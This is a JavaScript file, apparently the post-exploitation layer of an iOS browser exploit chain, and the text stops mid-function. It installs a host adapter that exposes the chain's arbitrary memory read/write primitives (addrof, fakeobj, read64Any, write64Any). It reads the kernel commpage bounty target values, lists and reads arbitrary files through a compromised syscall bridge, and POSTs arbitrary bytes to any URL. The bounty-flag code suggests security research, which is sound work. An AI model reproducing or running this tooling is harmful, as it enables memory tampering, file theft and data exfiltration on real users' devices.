/* Halfboard overlay injector + host adapter for a held chain page.
 *
 * Same mounting pattern as tools/demo_inject.js: fetches
 * /tools/halfboard.html and mounts it in a same-origin srcdoc iframe at
 * phone width (390 CSS px) scaled to cover the host layout viewport.  Before
 * mounting, installs parent.__halfHost = {openFileBrowser, getChainLog,
 * getStatus, getCapabilities, memRead, memWrite, getTargetFlags, copyText,
 * netFetch, readFile, listFiles, postUrl, getDeviceInfo, snapshotPage} so the
 * iframe reads the chain page's real functions/globals with safe fallbacks.
 *
 * Auto-show: this file is also the post-chain watcher.  It does NOT create
 * any DOM, iframe, fetch or timer beyond one lightweight completion poll
 * until the chain is complete; when it detects completion (window.sys present
 * plus a chain-completed signal: #w18ui text CHAIN COMPLETED/PARTIAL, or the
 * post-QEND __ncLoadBrowser hook, or __pg.g=1 + defuseResolvers, or
 * w18ready+held) it mounts and opens Halfboard immediately.  If the chain is
 * already complete when this injector runs, it mounts and opens immediately.
 * This keeps the chain page's pre-landing bytes and success path untouched.
 *
 * Run via the eval channel on the held page:
 *   (0,eval)(atob("<base64 of this file>"))
 */
(function () {
  try {
    var halfUserClosed = false;
    var halfWatchTimer = null;

    function hbHex(v) {
      try { return (v == null) ? null : "0x" + BigInt(v).toString(16); }
      catch (e) { return String(v); }
    }

    function hbParseBig(v) {
      if (typeof v === "bigint") return v;
      var s = String(v == null ? "" : v).trim();
      if (!s) throw new Error("empty value");
      var n;
      if (/^0x[0-9a-f]+$/i.test(s)) n = BigInt(s);
      else if (/^-?[0-9]+$/.test(s)) n = BigInt(s);
      else if (/^[0-9a-f]+$/i.test(s)) n = BigInt("0x" + s);
      else throw new Error("not a hex/dec integer: " + s);
      return n;
    }

    /* ---- completion detection (read-only; no DOM allocation) ---- */
    function hbCompleteSignal() {
      try {
        var sys = window.sys || window.NCSYS || null;
        if (!sys || (typeof sys !== "object" && typeof sys !== "function")) return null;
        var panel = document.getElementById("w18ui");
        var ptxt = (panel && panel.textContent) ? String(panel.textContent) : "";
        if (ptxt.indexOf("CHAIN COMPLETED") >= 0) return "panel:CHAIN COMPLETED";
        if (ptxt.indexOf("PARTIAL") >= 0) return "panel:PARTIAL";
        if (typeof window.__ncLoadBrowser === "function") return "hook:__ncLoadBrowser";
        if (window.__pg && window.__pg.g === 1 && typeof window.defuseResolvers === "function") return "gate:__pg.g+defuseResolvers";
        if (window.w18ready === true && String(window.w18status) === "held") return "state:held";
        return null;
      } catch (e) { return null; }
    }
    function hbIsComplete() { return !!hbCompleteSignal(); }

    function hbOpenFileBrowser() {
      try {
        if (typeof window.__ncLoadBrowser === "function") {
          var r = window.__ncLoadBrowser();
          var ok = r !== false;
          return { ok: ok, mode: "chain", msg: ok ? "" : "window.__ncLoadBrowser() returned false (window.sys not ready)" };
        }
        if (typeof window.__ncFbBoot === "function") {
          try { window.__ncFbBoot(); } catch (e) {}
          if (typeof window.__ncLoadBrowser === "function") {
            var r2 = window.__ncLoadBrowser();
            var ok2 = r2 !== false;
            return { ok: ok2, mode: "chain-boot", msg: ok2 ? "" : "window.__ncLoadBrowser() returned false (window.sys not ready)" };
          }
        }
        if (window.__fbFrame && window.__fbFrame.style) {
          window.__fbFrame.style.display = "block";
          return { ok: true, mode: "fb_inject", msg: "" };
        }
        return { ok: false, mode: "unavailable", msg: "embedded file browser hook (window.__ncLoadBrowser) is not present on this page" };
      } catch (e) {
        return { ok: false, mode: "error", msg: String(e && e.message || e) };
      }
    }

    function hbGetChainLog() {
      var out = { source: "none", lines: [], panel: "", count: 0, ts: Date.now(), live: false };
      try {
        var lines = [];
        var src = [];
        var log = null;
        try { log = window.__log; } catch (e) { log = null; }
        if (Object.prototype.toString.call(log) === "[object Array]" && log.length) {
          var start = log.length > 4000 ? log.length - 4000 : 0;
          for (var i = start; i < log.length; i++) lines.push(String(log[i]));
          src.push("window.__log");
        }
        if (!lines.length) {
          var res = document.getElementById("result");
          if (res && res.textContent) {
            lines = String(res.textContent).split(/\r?\n/);
            while (lines.length && !lines[lines.length - 1]) lines.pop();
            if (lines.length) src.push("#result");
          }
        }
        var panel = "";
        var ui = document.getElementById("w18ui");
        if (ui && ui.textContent) {
          panel = String(ui.textContent).replace(/[ \t]+\n/g, "\n").replace(/\n{3,}/g, "\n\n").trim();
          if (panel.length > 30000) panel = panel.slice(0, 30000) + "\n… (truncated)";
          if (panel) src.push("#w18ui");
        }
        if (!panel) {
          try {
            if (window.w18info) panel = JSON.stringify(window.w18info, null, 2);
          } catch (e) {}
        }
        out.lines = lines;
        out.panel = panel || "";
        out.count = lines.length;
        out.source = src.length ? src.join(" + ") : "none";
        out.live = !!(src.length || window.sys || window.NCSYS || window.__pg ||
          (typeof window.w18ready !== "undefined") ||
          (typeof window.__ncLoadBrowser === "function") || (typeof window.__ncFbBoot === "function"));
      } catch (e) {
        out.error = String(e && e.message || e);
      }
      return out;
    }

    function hbSanitizeInfo(info) {
      if (!info || typeof info !== "object") return null;
      var out = {};
      var keys = ["version", "stage", "status", "base", "Hbuf", "evCell", "veto"];
      for (var i = 0; i < keys.length; i++) {
        var k = keys[i], v;
        try { v = info[k]; } catch (e) { continue; }
        if (v == null) { out[k] = v; continue; }
        var t = typeof v;
        if (t === "string" || t === "number" || t === "boolean") out[k] = v;
        else if (t === "bigint") out[k] = "0x" + v.toString(16);
        else {
          try { out[k] = JSON.parse(JSON.stringify(v)); }
          catch (e2) { out[k] = String(v); }
        }
      }
      return out;
    }

    function hbGetStatus() {
      var out = { live: false, ts: Date.now(), hostVersion: "2.0" };
      try {
        var sys = null, pg = null, info = null;
        try { sys = window.sys || window.NCSYS || null; } catch (e) {}
        try { pg = window.__pg || null; } catch (e) {}
        try { info = window.w18info || null; } catch (e) {}
        var st = null;
        if (sys && typeof sys.status === "function") {
          try { st = sys.status(); } catch (e) { out.sysError = String(e && e.message || e); }
        }
        var hasLog = false;
        try { hasLog = Object.prototype.toString.call(window.__log) === "[object Array]" && window.__log.length > 0; } catch (e) {}
        out.live = !!(sys || pg || (typeof window.w18ready !== "undefined") ||
          (typeof window.__ncLoadBrowser === "function") || (typeof window.__ncFbBoot === "function") ||
          hasLog || info);
        out.complete = hbIsComplete();
        out.completeSignal = hbCompleteSignal();
        out.autoShown = !!window.__halfAutoShown;
        out.sysPresent = !!sys;
        out.sysMethodCount = 0;
        if (sys) { try { out.sysMethodCount = Object.keys(sys).length; } catch (e) {} }
        out.S = null; out.tb = null; out.pf = null; out.h = null; out.b = null;
        out.slots = null; out.slotNames = null; out.bad = null; out.tmp = null; out.backend = null;
        if (st && typeof st === "object") {
          out.S = st.S != null ? String(st.S) : null;
          out.tb = st.tb != null ? String(st.tb) : null;
          out.pf = st.pf != null ? String(st.pf) : null;
          out.h = st.h != null ? String(st.h) : null;
          out.b = st.b != null ? String(st.b) : null;
          out.tmp = st.tmp != null ? String(st.tmp) : null;
          out.backend = st.backend != null ? String(st.backend) : null;
          if (Array.isArray(st.slots)) {
            out.slots = st.slots.length;
            out.slotNames = st.slots.slice(0, 80).map(String);
          } else if (typeof st.slots === "number") {
            out.slots = st.slots;
          } else if (st.slots && typeof st.slots === "object") {
            try { var ks = Object.keys(st.slots); out.slots = ks.length; out.slotNames = ks.slice(0, 80); } catch (e) {}
          }
          if (Array.isArray(st.bad)) out.bad = st.bad.length;
          else if (typeof st.bad === "number") out.bad = st.bad;
          else if (st.bad && typeof st.bad === "object") {
            try { out.bad = Object.keys(st.bad).length; } catch (e) {}
          }
        }
        if (!out.S && pg && pg.S != null) out.S = hbHex(pg.S);
        if (!out.tmp) { try { out.tmp = window.__ncTmpRoot || null; } catch (e) {} }
        out.gate = !!(pg && pg.g === 1);
        out.chainReady = !!window.w18ready;
        try { out.chainStatus = (typeof window.w18status !== "undefined" && window.w18status !== null) ? String(window.w18status) : null; }
        catch (e) { out.chainStatus = null; }
        out.info = hbSanitizeInfo(info);
        out.stage = (info && info.stage != null) ? String(info.stage) : "";
        try { out.pageTitle = document.title || ""; } catch (e) { out.pageTitle = ""; }
        try { out.href = location.href || ""; } catch (e) { out.href = ""; }
        out.helpers = {
          read64Any: typeof window.read64Any,
          write64Any: typeof window.write64Any,
          read64: typeof window.read64,
          write64: typeof window.write64,
          read32: typeof window.read32,
          write32: typeof window.write32,
          readBytes: typeof window.readBytes,
          writeBytes: typeof window.writeBytes,
          addrof: typeof window.addrof,
          fakeobj: typeof window.fakeobj,
          retarget: typeof window.retarget,
          restorePtr: typeof window.restorePtr,
          sys: typeof sys
        };
        out.prims = {
          read: typeof window.read64Any === "function" || typeof window.__rr === "function",
          write: typeof window.write64Any === "function",
          addrof: typeof window.addrof === "function",
          NCX: !!window.NCX,
          gate: out.gate,
          ARR: !!window.__ARR
        };
        out.fbHook = typeof window.__ncLoadBrowser === "function" || typeof window.__ncFbBoot === "function";
        out.fbMounted = !!window.__fbFrame;
        out.fbVisible = !!(window.__fbRoot && window.__fbRoot.style && window.__fbRoot.style.display !== "none");
        try { out.logCount = Object.prototype.toString.call(window.__log) === "[object Array]" ? window.__log.length : 0; }
        catch (e) { out.logCount = 0; }
        var origin = Date.now();
        try {
          if (window.performance && typeof window.performance.timeOrigin === "number") origin = window.performance.timeOrigin;
          else if (typeof window.__halfMountedAt === "number") origin = window.__halfMountedAt;
        } catch (e) {}
        out.uptimeStart = origin;
        out.uptimeMs = Math.max(0, Date.now() - origin);
      } catch (e) {
        out.error = String(e && e.message || e);
      }
      return out;
    }

    function hbGetCapabilities() {
      var out = { ts: Date.now(), complete: hbIsComplete(), completeSignal: hbCompleteSignal(), autoShown: !!window.__halfAutoShown };
      try {
        var sys = window.sys || window.NCSYS || null;
        out.sysPresent = !!sys;
        out.sysMethods = [];
        if (sys) { try { out.sysMethods = Object.keys(sys); } catch (e) {} }
        var names = ["read64Any", "write64Any", "read64", "write64", "read32", "write32",
          "readBytes", "writeBytes", "readStr", "writeStr", "addrof", "fakeobj",
          "retarget", "restorePtr", "armWin", "defuseResolvers", "holdcheck", "holdcheckJSON"];
        out.helpers = {};
        for (var i = 0; i < names.length; i++) {
          try { out.helpers[names[i]] = typeof window[names[i]]; } catch (e) { out.helpers[names[i]] = "err"; }
        }
        out.globals = {
          sys: typeof sys, NCSYS: typeof window.NCSYS, NCX: typeof window.NCX,
          __pg: typeof window.__pg, __ARR: typeof window.__ARR, __EV: typeof window.__EV,
          __nc: typeof window.__nc, w18ready: typeof window.w18ready,
          w18status: typeof window.w18status, w18info: typeof window.w18info
        };
        out.pasteboard = {
          execCommand: (typeof document.execCommand === "function"),
          clipboard: !!(navigator && navigator.clipboard && typeof navigator.clipboard.writeText === "function"),
          chainHelper: false
        };
        out.fileBrowser = {
          loadBrowser: typeof window.__ncLoadBrowser,
          fbBoot: typeof window.__ncFbBoot,
          fbFrame: !!window.__fbFrame
        };
        out.page = { href: String(location.href || ""), title: String(document.title || "") };
      } catch (e) { out.error = String(e && e.message || e); }
      return out;
    }

    function hbMemRead(addr) {
      try {
        var a = hbParseBig(addr);
        if (a < 0n || a > 0xffffffffffffffffn) return { ok: false, error: "address out of 64-bit range" };
        var R = null;
        if (typeof window.read64Any === "function") R = window.read64Any;
        else if (typeof window.__rr === "function") R = window.__rr;
        else if (typeof window.read64 === "function") R = window.read64;
        if (!R) return { ok: false, error: "read64Any/__rr/read64 not exposed by held page" };
        var v = R(a);
        if (v == null) return { ok: false, error: "read returned null (gate/window refusal)", addr: "0x" + a.toString(16) };
        v = BigInt(v);
        return { ok: true, addr: "0x" + a.toString(16), hex: "0x" + v.toString(16), dec: v.toString(), value: v.toString() };
      } catch (e) {
        return { ok: false, error: String(e && e.message || e) };
      }
    }

    function hbMemWrite(addr, value) {
      try {
        var a = hbParseBig(addr);
        var v = hbParseBig(value);
        if (a < 0n || a > 0xffffffffffffffffn) return { ok: false, error: "address out of 64-bit range" };
        if (v < 0n || v > 0xffffffffffffffffn) return { ok: false, error: "value out of unsigned 64-bit range" };
        var W = null;
        if (typeof window.write64Any === "function") W = window.write64Any;
        else if (typeof window.write64 === "function") W = window.write64;
        if (!W) return { ok: false, error: "write64Any/write64 not exposed by held page" };
        var res = W(a, v);
        var ok = res === true;
        var rb = null;
        try {
          var R = (typeof window.read64Any === "function") ? window.read64Any :
                  (typeof window.__rr === "function") ? window.__rr :
                  (typeof window.read64 === "function") ? window.read64 : null;
          if (R) rb = R(a);
        } catch (e) {}
        var rbHex = (rb == null) ? null : "0x" + BigInt(rb).toString(16);
        return {
          ok: ok, addr: "0x" + a.toString(16), value: "0x" + v.toString(16),
          readback: rbHex, verified: (rb != null && BigInt(rb) === v)
        };
      } catch (e) {
        return { ok: false, error: String(e && e.message || e) };
      }
    }

    /* ---- Apple Security Bounty Target Flags (commpage) ----
     * XNU publishes four boot-random 64-bit values in the user commpage data
     * page (osfmk/arm/cpu_capabilities.h), all relative to
     * _COMM_PAGE64_BASE_ADDRESS = 0x0000000FFFFFC000 (one 16K r-- page in
     * every 64-bit user process):
     *   +0x320 _COMM_PAGE_ASB_TARGET_VALUE       (USR value)
     *   +0x328 _COMM_PAGE_ASB_TARGET_ADDRESS     (USR target address)
     *   +0x330 _COMM_PAGE_ASB_TARGET_KERN_VALUE  (KERN value)
     *   +0x338 _COMM_PAGE_ASB_TARGET_KERN_ADDRESS(KERN target address)
     * The JS read64Any/__rr retarget reader cannot safely serve this page:
     * for base+0 it stands on a JSC IndexingHeader at base-8, which is in the
     * unmapped guard page below 0xFFFFFC000, and for the ASB qwords the
     * header at +0x318 is zero (publicLength 0 -> null).  The native
     * sys.memmove wrapper (__jsc_ops operationMemoryCopy -> libc memmove)
     * copies from any mapped source into a scratch Uint8Array backing store
     * with no header dependency, so use that for the commpage read. */
    var HB_COMMPAGE_BASE = 0xFFFFFC000n;        /* _COMM_PAGE64_BASE_ADDRESS */
    var HB_ASB_VALUE_OFF = 0x320n;              /* _COMM_PAGE_ASB_TARGET_VALUE */
    var HB_ASB_ADDR_OFF = 0x328n;               /* _COMM_PAGE_ASB_TARGET_ADDRESS */
    var HB_ASB_KERN_VALUE_OFF = 0x330n;         /* _COMM_PAGE_ASB_TARGET_KERN_VALUE */
    var HB_ASB_KERN_ADDR_OFF = 0x338n;          /* _COMM_PAGE_ASB_TARGET_KERN_ADDRESS */
    var HB_ASB_READ_LEN = 0x340n;               /* base+0 .. base+0x340 (sig + 4 qwords) */
    var HB_COMMPAGE_SIG = 0x656761706d6d6f63n; /* "commpage" (LE qword at +0) */
    var HB_SCRATCH_HDR = 0x2000000020000000n;   /* fresh JSC IndexingHeader */

    /* Absolute 64-bit read through the chain's JS primitives.  Try every
     * available reader (read64Any, __rr, read64) and return the first
     * non-null value; null on absence/refusal.  Not used for the commpage
     * itself (see hbReadCommpage); used for the scratch Uint8Array cell. */
    function hbRead64(addr) {
      var list = [];
      try { if (typeof window.read64Any === "function") list.push(window.read64Any); } catch (e) {}
      try { if (typeof window.__rr === "function" && list.indexOf(window.__rr) < 0) list.push(window.__rr); } catch (e) {}
      try { if (typeof window.read64 === "function" && list.indexOf(window.read64) < 0) list.push(window.read64); } catch (e) {}
      for (var i = 0; i < list.length; i++) {
        try {
          var v = list[i](addr);
          if (v != null) return BigInt(v);
        } catch (e) {}
      }
      return null;
    }

    /* Read the commpage signature + four ASB qwords with sys.memmove into a
     * private scratch ArrayBuffer.  Returns raw BigInts or {ok:false,note}.
     * No write is ever made to the commpage. */
    function hbReadCommpage() {
      var out = { ok: false, sig: null, user: null, addrUser: null,
                  kern: null, addrKern: null, method: null, note: null };
      var sys = null;
      try { sys = window.sys || window.NCSYS || null; } catch (e) { sys = null; }
      if (!sys || typeof sys.memmove !== "function") {
        out.note = "commpage read needs window.sys.memmove (read64Any cannot read base: IndexingHeader at base-8 is unmapped)";
        return out;
      }
      var addrof = null;
      try { addrof = window.addrof; } catch (e) { addrof = null; }
      if (typeof addrof !== "function") {
        out.note = "commpage read needs window.addrof for the scratch buffer";
        return out;
      }
      try {
        var buf = new ArrayBuffer(0x400);
        var u8 = new Uint8Array(buf);
        var dv = new DataView(buf);
        var cell = addrof(u8);
        if (cell == null) { out.note = "addrof(Uint8Array) returned null"; return out; }
        var vec = hbRead64(BigInt(cell) + 0x10n);   /* JSArrayBufferView::m_vector */
        if (vec == null) { out.note = "could not read scratch Uint8Array data pointer"; return out; }
        var dataAddr = BigInt(vec) & 0x00ffffffffffffffn; /* strip arm64e MTE top byte */
        if (!dataAddr || (dataAddr & 7n) !== 0n) {
          out.note = "scratch data pointer invalid: 0x" + dataAddr.toString(16);
          return out;
        }
        /* dst = data+8; valid IndexingHeader at dst-8 (data+0) and at
         * cal-8 (data+0x40) for sys.memmove's [dst+0x40] slot write. */
        dv.setBigUint64(0, HB_SCRATCH_HDR, true);
        dv.setBigUint64(0x40, HB_SCRATCH_HDR, true);
        var dst = dataAddr + 8n;
        var r = sys.memmove(dst, HB_COMMPAGE_BASE, Number(HB_ASB_READ_LEN));
        if (!r || r.ok !== true) {
          out.note = "sys.memmove commpage read failed: " +
            String((r && (r.e || r.xe || r.note)) || "no result");
          return out;
        }
        var sig = dv.getBigUint64(8, true);
        out.sig = "0x" + sig.toString(16);
        if (sig !== HB_COMMPAGE_SIG) {
          out.note = "commpage signature mismatch at 0x" + HB_COMMPAGE_BASE.toString(16) +
                     " (got 0x" + sig.toString(16) + ") -- unknown layout/build";
          return out;
        }
        out.user = dv.getBigUint64(8 + Number(HB_ASB_VALUE_OFF), true);
        out.addrUser = dv.getBigUint64(8 + Number(HB_ASB_ADDR_OFF), true);
        out.kern = dv.getBigUint64(8 + Number(HB_ASB_KERN_VALUE_OFF), true);
        out.addrKern = dv.getBigUint64(8 + Number(HB_ASB_KERN_ADDR_OFF), true);
        out.method = "sys.memmove";
        out.ok = true;
        return out;
      } catch (e) {
        out.note = String(e && e.message || e);
        return out;
      }
    }

    function hbGetTargetFlags() {
      var out = { ok: false, base: "0x" + HB_COMMPAGE_BASE.toString(16),
                  user: null, kern: null, addrUser: null, addrKern: null,
                  build: null, note: null };
      try {
        var pg = null;
        try { pg = window.__pg || null; } catch (e) { pg = null; }
        if (pg && pg.g !== 1) {
          out.note = "mapping gate closed (__pg.g=" + String(pg.g) + ")";
          return out;
        }
        var cp = hbReadCommpage();
        if (!cp.ok) { out.note = cp.note || "commpage read failed"; return out; }
        out.user = "0x" + cp.user.toString(16);
        out.addrUser = "0x" + cp.addrUser.toString(16);
        out.kern = "0x" + cp.kern.toString(16);
        out.addrKern = "0x" + cp.addrKern.toString(16);
        try { out.build = String(navigator.userAgent || ""); } catch (e) { out.build = null; }
        out.ok = true;
        out.note = (pg ? "gate open" : "gate not exposed") + " · boot-random · " + cp.method;
      } catch (e) {
        out.note = String(e && e.message || e);
      }
      return out;
    }

    /* Clipboard: the held page exposes no chain-level pasteboard helper; the
     * page's own path is the DOM copy command (document.execCommand('copy')
     * on a selected textarea) with navigator.clipboard.writeText as fallback.
     * Both need a real in-page tap (transient user activation); a programmatic
     * eval call without user activation is rejected by WebKit. */
    function hbCopyText(text) {
      return new Promise(function (resolve) {
        var out = { ok: false, method: null, exec: null, clip: null, err: null,
                    userActivation: null };
        text = String(text == null ? "" : text);
        try {
          if (typeof navigator !== "undefined" && navigator.userActivation) {
            out.userActivation = { active: !!navigator.userActivation.isActive, been: !!navigator.userActivation.hasBeenActive };
          }
        } catch (e) {}
        var ta = null;
        try {
          ta = document.createElement("textarea");
          ta.value = text;
          ta.setAttribute("readonly", "");
          ta.style.cssText = "position:fixed;left:4px;top:4px;width:200px;height:60px;z-index:2147483647;opacity:0.01;";
          document.body.appendChild(ta);
          ta.focus(); ta.select();
          try { out.exec = !!document.execCommand("copy"); }
          catch (e) { out.err = String(e && e.message || e); }
          if (out.exec) { out.ok = true; out.method = "document.execCommand('copy') on held page (in-page tap)"; }
        } catch (e) { out.err = String(e && e.message || e); }
        try {
          if (ta) { ta.value = ""; ta.blur(); if (ta.parentNode) ta.parentNode.removeChild(ta); }
        } catch (e) {}
        if (out.ok) { resolve(out); return; }
        var settled = false;
        function fin() { if (settled) return; settled = true; resolve(out); }
        try {
          if (navigator && navigator.clipboard && typeof navigator.clipboard.writeText === "function") {
            out.clip = "called";
            navigator.clipboard.writeText(text).then(function () {
              out.ok = true; out.clip = "ok";
              out.method = "navigator.clipboard.writeText on held page (in-page tap)";
              fin();
            }, function (e) {
              out.clip = "err:" + String(e && e.name || e);
              out.err = out.err || out.clip;
              fin();
            });
            setTimeout(function () { if (!out.ok && out.clip === "called") { out.clip = "timeout"; fin(); } }, 2500);
            return;
          }
        } catch (e) { out.clip = "err:" + String(e && e.message || e); }
        fin();
      });
    }

    function hbNetFetch(url) {
      return new Promise(function (resolve) {
        var out = { ok: false, url: String(url == null ? "" : url), status: null,
                    statusText: "", headers: [], contentType: "", bytes: null,
                    preview: "", error: null };
        try {
          if (typeof fetch !== "function") throw new Error("fetch is not available in the held page");
          fetch(out.url, { method: "GET", cache: "no-store" }).then(function (r) {
            out.status = r.status;
            out.statusText = r.statusText || "";
            var h = {};
            try { r.headers.forEach(function (v, k) { h[k] = v; }); } catch (e) {}
            out.headers = Object.keys(h).map(function (k) { return [k, h[k]]; });
            out.contentType = h["content-type"] || "";
            return r.text().then(function (t) {
              out.bytes = (typeof TextEncoder === "function") ? new TextEncoder().encode(t).length : t.length;
              out.preview = t.slice(0, 500);
              out.body = t.slice(0, 16384);
              out.ok = true;
              resolve(out);
            }, function (e) { out.error = String(e && e.message || e); resolve(out); });
          }, function (e) { out.error = String(e && e.message || e); resolve(out); });
        } catch (e) {
          out.error = String(e && e.message || e);
          resolve(out);
        }
      });
    }

    /* ---- file read / list through the held page's window.sys ---- */
    function hbSys() {
      try {
        var s = window.sys || window.NCSYS || null;
        return (s && (typeof s === "object" || typeof s === "function")) ? s : null;
      } catch (e) { return null; }
    }
    function hbIsErr(r) {
      return r instanceof Error || !!(r && typeof r === "object" && (r.e !== undefined || r.error !== undefined));
    }
    function hbErrText(r) {
      if (!r) return "unknown error";
      if (r instanceof Error) return r.message || String(r);
      if (typeof r === "string") return r;
      var code = (r.e !== undefined) ? r.e : (r.error !== undefined ? r.error : "");
      var note = r.note || r.m || r.message || "";
      return note ? (code ? code + " — " + note : String(note)) : (code ? String(code) : "unknown error");
    }
    function hbHexOfBytes(u8) {
      var out = "";
      for (var i = 0; i < u8.length; i++) out += (u8[i] < 16 ? "0" : "") + u8[i].toString(16);
      return out;
    }
    function hbBytesFromHex(hex) {
      var s = String(hex || "").replace(/[^0-9a-fA-F]/g, "");
      var out = new Uint8Array(Math.floor(s.length / 2));
      for (var i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16);
      return out;
    }
    function hbCall(fn, ctx, args) {
      var r = fn.apply(ctx, args || []);
      if (r && typeof r.then === "function") return r;
      return Promise.resolve(r);
    }
    async function hbReadFile(path, maxBytes) {
      var out = { ok: false, path: String(path == null ? "" : path), size: null, bytes: 0,
                  hex: "", text: null, binary: false, truncated: false, readCalls: 0, error: null };
      try {
        if (!out.path || out.path.charAt(0) !== "/") { out.error = "path must be absolute (start with /)"; return out; }
        var sys = hbSys();
        if (!sys) { out.error = "window.sys is not exposed by the held page"; return out; }
        if (typeof sys.open !== "function" || typeof sys.read !== "function" || typeof sys.close !== "function") {
          out.error = "window.sys.open/read/close not available on this page";
          return out;
        }
        var limit = Number(maxBytes);
        if (!isFinite(limit) || limit <= 0) limit = 65536;
        limit = Math.min(Math.floor(limit), 262144);
        var O_CLOEXEC = 0x1000000;
        var op = await hbCall(sys.open, sys, [out.path, O_CLOEXEC, { keep: true }]);
        if (hbIsErr(op) && out.path.length === 4 && out.path.charAt(3) !== "/") {
          var op2 = await hbCall(sys.open, sys, [out.path + "/", O_CLOEXEC, { keep: true }]);
          if (!hbIsErr(op2)) { op = op2; out.path = out.path + "/"; }
        }
        if (hbIsErr(op) || !op || op.fd == null) { out.error = "open failed: " + hbErrText(op); return out; }
        var fds = Array.isArray(op.fds) ? op.fds.slice() : [];
        if (fds.indexOf(op.fd) < 0) fds.push(op.fd);
        try {
          if (typeof sys.fstat64 === "function") {
            try {
              var fr = await hbCall(sys.fstat64, sys, [op.fd]);
              if (!hbIsErr(fr) && fr && fr.size != null) out.size = Number(fr.size);
            } catch (e) {}
          }
          if (typeof sys.lseek === "function") {
            try { await hbCall(sys.lseek, sys, [op.fd, 0]); } catch (e) {}
          }
          var chunks = [], total = 0;
          for (var i = 0; i < 3000 && total < limit; i++) {
            var want = Math.min(96, limit - total);
            var rr = await hbCall(sys.read, sys, [op.fd, want]);
            out.readCalls++;
            if (hbIsErr(rr)) { out.error = "read failed: " + hbErrText(rr); break; }
            var chunk;
            if (rr && typeof rr.hex === "string") chunk = hbBytesFromHex(rr.hex);
            else if (rr && Array.isArray(rr.bytes)) chunk = new Uint8Array(rr.bytes);
            else if (rr && rr.bytes && rr.bytes.buffer) chunk = new Uint8Array(rr.bytes.buffer, rr.bytes.byteOffset || 0, rr.bytes.byteLength || rr.bytes.length);
            else chunk = new Uint8Array(0);
            if (!chunk.length) break;
            if (total + chunk.length > limit) chunk = chunk.subarray(0, limit - total);
            chunks.push(chunk); total += chunk.length;
            if (rr && rr.eof === true) break;
          }
          var all = new Uint8Array(total), off = 0;
          for (var k = 0; k < chunks.length; k++) { all.set(chunks[k], off); off += chunks[k].length; }
          out.bytes = total;
          out.hex = hbHexOfBytes(all);
          if (out.size != null && out.size > total) out.truncated = true;
          try { out.text = new TextDecoder("utf-8", { fatal: true }).decode(all); }
          catch (e) { out.text = null; out.binary = true; }
          out.ok = !out.error;
        } finally {
          for (var j = 0; j < fds.length; j++) {
            try { await hbCall(sys.close, sys, [fds[j]]); } catch (e) {}
          }
        }
      } catch (e) { out.error = String(e && e.message || e); }
      return out;
    }
    async function hbListFiles(dir) {
      var out = { ok: false, dir: String(dir == null ? "/" : (dir || "/")), entries: [], count: 0, error: null };
      try {
        var sys = hbSys();
        if (!sys) { out.error = "window.sys is not exposed by the held page"; return out; }
        var np = out.dir || "/";
        if (typeof sys.listdir === "function") {
          var res = await hbCall(sys.listdir, sys, [np, {}]);
          if (hbIsErr(res) && np !== "/") {
            var code = String((res && res.e) || "");
            if (code === "absent" || code === "ENOENT" || code === "nofd") {
              var res2 = await hbCall(sys.listdir, sys, [np + "/", {}]);
              if (!hbIsErr(res2)) { res = res2; out.dir = np + "/"; }
            }
          }
          if (hbIsErr(res)) { out.error = "listdir failed: " + hbErrText(res); return out; }
          var entries = Array.isArray(res && res.entries) ? res.entries : [];
          out.entries = entries.slice(0, 500).map(function (e) {
            return { name: String(e && e.name || ""), type: String(e && e.type || ""), ino: e && e.ino != null ? String(e.ino) : "" };
          });
          out.count = out.entries.length;
          out.ok = true;
          return out;
        }
        if (typeof sys.opendir === "function" && typeof sys.readdir === "function") {
          var od = await hbCall(sys.opendir, sys, [np]);
          if (hbIsErr(od)) { out.error = "opendir failed: " + hbErrText(od); return out; }
          var id = (od && (od.id != null ? od.id : od.dir)) != null ? (od.id != null ? od.id : od.dir) : od;
          var all = [];
          try {
            for (var i = 0; i < 100; i++) {
              var rd = await hbCall(sys.readdir, sys, [id]);
              if (hbIsErr(rd)) { out.error = "readdir failed: " + hbErrText(rd); break; }
              var batch = Array.isArray(rd && rd.entries) ? rd.entries : [];
              for (var b = 0; b < batch.length && all.length < 500; b++) {
                all.push({ name: String(batch[b] && batch[b].name || ""), type: String(batch[b] && batch[b].type || ""), ino: batch[b] && batch[b].ino != null ? String(batch[b].ino) : "" });
              }
              if (rd && rd.done) break;
              if (!batch.length) break;
            }
          } finally {
            if (typeof sys.closedir === "function") { try { await hbCall(sys.closedir, sys, [id]); } catch (e) {} }
          }
          out.entries = all; out.count = all.length; out.ok = !out.error;
          return out;
        }
        out.error = "window.sys exposes no listdir/opendir/readdir on this page";
      } catch (e) { out.error = String(e && e.message || e); }
      return out;
    }
    function hbPostUrl(url, body, contentType, asHex) {
      return new Promise(function (resolve) {
        var out = { ok: false, url: String(url == null ? "" : url), status: null, statusText: "",
                    responseBytes: null, responsePreview: "", contentType: "", sentBytes: null, error: null };
        try {
          if (typeof fetch !== "function") throw new Error("fetch is not available in the held page");
          if (!out.url) throw new Error("empty URL");
          var ct = String(contentType || "application/octet-stream");
          var payload;
          if (asHex) {
            var bytes = hbBytesFromHex(body);
            payload = bytes;
            out.sentBytes = bytes.length;
          } else if (typeof body === "string") {
            payload = body;
            out.sentBytes = (typeof TextEncoder === "function") ? new TextEncoder().encode(body).length : body.length;
          } else if (body && typeof body.byteLength === "number") {
            payload = body;
            out.sentBytes = body.byteLength;
          } else {
            payload = String(body == null ? "" : body);
            out.sentBytes = (typeof TextEncoder === "function") ? new TextEncoder().encode(payload).length : payload.length;
          }
          fetch(out.url, { method: "POST", cache: "no-store", headers: { "content-type": ct }, body: payload }).then(function (r) {
            out.status = r.status;
            out.statusText = r.statusText || "";
            try { var c = r.headers.get("content-type"); if (c) out.contentType = c; } catch (e) {}
            return r.text().then(function (t) {
              out.responseBytes = (typeof TextEncoder === "function") ? new TextEncoder().encode(t).length : t.length;
              out.responsePreview = t.slice(0, 500);
              out.ok = true;
              resolve(out);
            }, function (e) { out.error = String(e && e.message || e); resolve(out); });
          }, function (e) { out.error = String(e && e.message || e); resolve(out); });
        } catch (e) {
          out.error = String(e && e.message || e);
          resolve(out);
        }
      });
    }
    var HB_CHIP_BY_MODEL = { "iPhone18,4": "A19 Pro" };
    function hbParseBuildInfo() {
      var info = { osVersion: "", osBuild: "", deviceModel: "" };
      var build = null;
      try {
        if (typeof BUILD !== "undefined" && BUILD && typeof BUILD === "object") build = BUILD;
      } catch (e) {}
      if (!build) {
        try {
          if (window.BUILD && typeof window.BUILD === "object") build = window.BUILD;
        } catch (e) {}
      }
